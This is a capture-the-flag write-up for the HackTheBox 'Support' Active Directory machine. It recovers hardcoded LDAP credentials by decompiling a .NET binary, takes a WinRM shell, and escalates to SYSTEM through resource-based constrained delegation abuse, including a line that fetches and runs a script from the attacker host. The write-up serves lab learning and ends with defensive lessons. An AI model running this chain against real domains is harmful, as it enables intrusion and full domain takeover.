# Support — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Category](https://img.shields.io/badge/Category-AD%20%7C%20SMB%20%7C%20LDAP%20%7C%20RBCD-red)

---

## Overview

Support is an **Easy** Windows machine built around an Active Directory environment. The attack chain starts with anonymous access to a non-standard SMB share holding a custom .NET utility, and ends with a full Resource-Based Constrained Delegation (RBCD) abuse to impersonate the Administrator.

```
Guest SMB share (support-tools) → UserInfo.exe (.NET binary)
  └─► decompile → XOR/Base64-obfuscated LDAP credential (support\ldap)
        └─► LDAP enumeration → plaintext password in support user's info attribute
              └─► WinRM as support → user flag
                    └─► Shared Support Accounts group → GenericAll on DC computer object
                          └─► RBCD + S4U2Proxy → Administrator ticket → SYSTEM → root flag
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="support.htb"
export DC_HOST="dc.support.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
```

---

## 1. Recon

```bash
nmap -sV -sC -p- -T4 "$TARGET_IP"
```

The port profile is immediately recognisable as a **Domain Controller**:

```text
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp open  mc-nmf        .NET Message Framing
```

The domain is **`support.htb`**. Add both names and sync the clock (Kerberos is picky):

```bash
echo "$TARGET_IP $HOST $DC_HOST" | sudo tee -a /etc/hosts
sudo timedatectl set-ntp false
sudo ntpdate "$TARGET_IP"
```

---

## 2. Enumeration — Anonymous SMB

Check available shares with guest credentials:

```bash
netexec smb "$TARGET_IP" -u guest -p '' --shares
```

```text
Share          Permissions Remark
ADMIN$         NO ACCESS   Remote Admin
C$             NO ACCESS   Default share
IPC$           READ        Remote IPC
NETLOGON       NO ACCESS   Logon server share
support-tools  READ        support staff tools
SYSVOL         NO ACCESS   Logon server share
```

**`support-tools`** stands out — a non-standard share with guest read access.

```bash
smbclient //"$TARGET_IP"/support-tools -U "guest" -p ''
```

```text
7-ZipPortable_21.07.paf.exe
npp.8.4.1.portable.x64.zip
putty.exe
SysinternalsSuite.zip
UserInfo.exe.zip
windirstat1_1_2_setup.exe
WiresharkPortable64_3.6.5.paf.exe
```

Most files are well-known third-party tools dated May 2022. **`UserInfo.exe.zip`** is different — a custom binary added in July 2022, a month after the rest. That is the target.

```bash
get UserInfo.exe.zip
```

---

## 3. .NET Binary Analysis — Recovering the LDAP Credential

Unzip the archive:

```bash
unzip UserInfo.exe.zip
```

This extracts `UserInfo.exe`, `UserInfo.exe.config`, and a set of .NET dependency DLLs. The config confirms **.NET Framework 4.8**, meaning the binary compiles to MSIL and can be trivially decompiled.

### 3.1 — Decompilation

```bash
dotnet tool install ilspycmd -g --version 7.2.1.416
~/.dotnet/tools/ilspycmd UserInfo.exe
```

The `Protected` class contains hardcoded credentials:

```csharp
internal class Protected
{
    private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E";
    private static byte[] key = Encoding.ASCII.GetBytes("armando");

    public static string getPassword()
    {
        byte[] array = Convert.FromBase64String(enc_password);
        byte[] array2 = array;
        for (int i = 0; i < array.Length; i++)
        {
            array2[i] = (byte)((uint)(array[i] ^ key[i % key.Length]) ^ 0xDFu);
        }
        return Encoding.Default.GetString(array2);
    }
}
```

And the usage:

```csharp
string password = Protected.getPassword();
entry = new DirectoryEntry("LDAP://support.htb", "support\\ldap", password);
```

The binary connects to LDAP as `support\ldap` with a password that is Base64-decoded, XOR'd against the key `armando`, then XOR'd against `0xDF`.

### 3.2 — Decrypting the Password

```python
import base64

enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E"
key = b"armando"
array = base64.b64decode(enc_password)
result = bytes([(b ^ key[i % len(key)]) ^ 0xDF for i, b in enumerate(array)])
print(result.decode())
```

```text
nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
```

Credential recovered: **`support\ldap : nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`**.

Verify it works:

```bash
netexec smb "$TARGET_IP" -u ldap -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -d "$HOST"
```

---

## 4. LDAP Enumeration — Password in User Attribute

With valid LDAP credentials, enumerate user objects and check their `description` and `info` fields — these are rarely monitored and commonly abused to store passwords:

```bash
ldapsearch -x -H ldap://"$TARGET_IP" \
  -D "support\ldap" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' \
  -b "DC=support,DC=htb" \
  "(objectClass=user)" sAMAccountName description info
```

One entry stands out:

```ldif
# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
info: Ironside47pleasure40Watchful
sAMAccountName: support
```

The **`support`** user has a plaintext password stored in the `info` attribute.

---

## 5. Initial Access — WinRM as support

Port **5985** (WinRM) was open in the nmap scan. Test the credential:

```bash
netexec winrm "$TARGET_IP" -u support -p 'Ironside47pleasure40Watchful' -d "$HOST"
# [+] support.htb\support:Ironside47pleasure40Watchful (Pwn3d!)
```

`Pwn3d!` confirms WinRM access. Get a shell:

```bash
evil-winrm -i "$TARGET_IP" -u support -p 'Ironside47pleasure40Watchful'
```

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> whoami
support\support
```

---

## 6. User Flag

```powershell
*Evil-WinRM* PS C:\Users\support\Documents> type C:\Users\support\Desktop\user.txt
```

```text

```

---

## 7. Privilege Escalation — GenericAll → RBCD → SYSTEM

### 7.1 — Group Memberships and ACLs

```powershell
whoami /groups
```

The non-default group is **`SUPPORT\Shared Support Accounts`**. Check what ACLs this group holds on the DC computer object:

```powershell
(Get-ACL "AD:$(Get-ADComputer DC | Select-Object -ExpandProperty DistinguishedName)").Access `
  | Where-Object {$_.IdentityReference -like "*Shared*"}
```

```text
ActiveDirectoryRights : GenericAll
InheritanceType       : All
AccessControlType     : Allow
IdentityReference     : SUPPORT\Shared Support Accounts
```

**`GenericAll` over the DC computer object** is full control — equivalent to being able to write any attribute on it. This enables **Resource-Based Constrained Delegation (RBCD) abuse**.

### 7.2 — RBCD Attack — Overview

RBCD allows a computer account to impersonate any user when authenticating to a service. The `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute on a computer object controls which accounts can delegate to it. With `GenericAll`, we can write this attribute ourselves.

The attack:

1. Create a fake computer account we control
2. Write its SID into the DC's delegation attribute
3. Use S4U2Proxy to get a Kerberos ticket impersonating Administrator for the DC's CIFS service
4. Use that ticket to get a shell

### 7.3 — Step 1 — Create a Fake Computer Account

Load Powermad (served from Kali) and create the account:

```powershell
# On Kali:
python3 -m http.server 80

# On target:
iex(iwr -UseBasicParsing http://$LHOST/Powermad.ps1)
New-MachineAccount -MachineAccount fakemachine -Password $(ConvertTo-SecureString 'Password123!' -AsPlainText -Force)
# [+] Machine account fakemachine added
```

### 7.4 — Step 2 — Write the RBCD Attribute

```powershell
$fakeSID = Get-ADComputer fakemachine | Select-Object -ExpandProperty SID
$SD = New-Object Security.AccessControl.RawSecurityDescriptor `
  -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($fakeSID))"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-ADComputer DC | Set-ADComputer -Replace @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}
```

Verify the attribute was written:

```powershell
Get-ADComputer DC -Properties msds-allowedtoactonbehalfofotheridentity `
  | Select-Object -ExpandProperty msds-allowedtoactonbehalfofotheridentity
```

```text
Path Owner                  Access
---- -----                  ------
     BUILTIN\Administrators SUPPORT\fakemachine$ Allow
```

### 7.5 — Step 3 — Request a Ticket Impersonating Administrator

From Kali, use impacket's `getST` to perform the S4U2Proxy exchange:

```bash
impacket-getST -spn cifs/"$DC_HOST" \
  -impersonate Administrator \
  -dc-ip "$TARGET_IP" \
  "$HOST/fakemachine$:Password123!"
```

```text
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_DC.support.htb@SUPPORT.HTB.ccache
```

### 7.6 — Step 4 — Use the Ticket to Get a Shell

```bash
export KRB5CCNAME=Administrator@cifs_"$DC_HOST"@SUPPORT.HTB.ccache
impacket-psexec -k -no-pass "$DC_HOST"
```

```text
[*] Found writable share ADMIN$
[*] Uploading file ...
[*] Creating service ... on DC.support.htb.....
[*] Starting service .....
Microsoft Windows [Version 10.0.20348.859]
C:\Windows\system32> whoami
nt authority\system
```

---

## 8. Root Flag

```powershell
C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
```

```text

```

---

## 9. Lessons Learned

- **.NET binaries are not protected by compilation.** MSIL decompiles to near-original C# source code in seconds. Hardcoded credentials in .NET apps are trivially extracted.
- **XOR obfuscation is not encryption.** The key (`armando`) shipped in the same binary as the ciphertext. Any scheme where the key travels with the payload provides no real security.
- **LDAP attribute abuse is underrated.** The `info`, `description`, and `comment` fields on AD user objects are readable by all authenticated users and never appear in standard password audits. Always enumerate them.
- **ACL misconfigurations are the most common AD privesc path.** `GenericAll` on a computer object grants enough control to fully compromise the domain. BloodHound or manual ACL queries should always be part of AD enumeration.
- **RBCD is a powerful and stealthy attack.** It requires no code execution on the DC, uses legitimate Kerberos mechanisms, and leaves minimal forensic trace compared to DCSync or pass-the-hash.
- **Always check WinRM (5985).** On Windows machines with domain credentials, it is often the cleanest initial foothold.

---

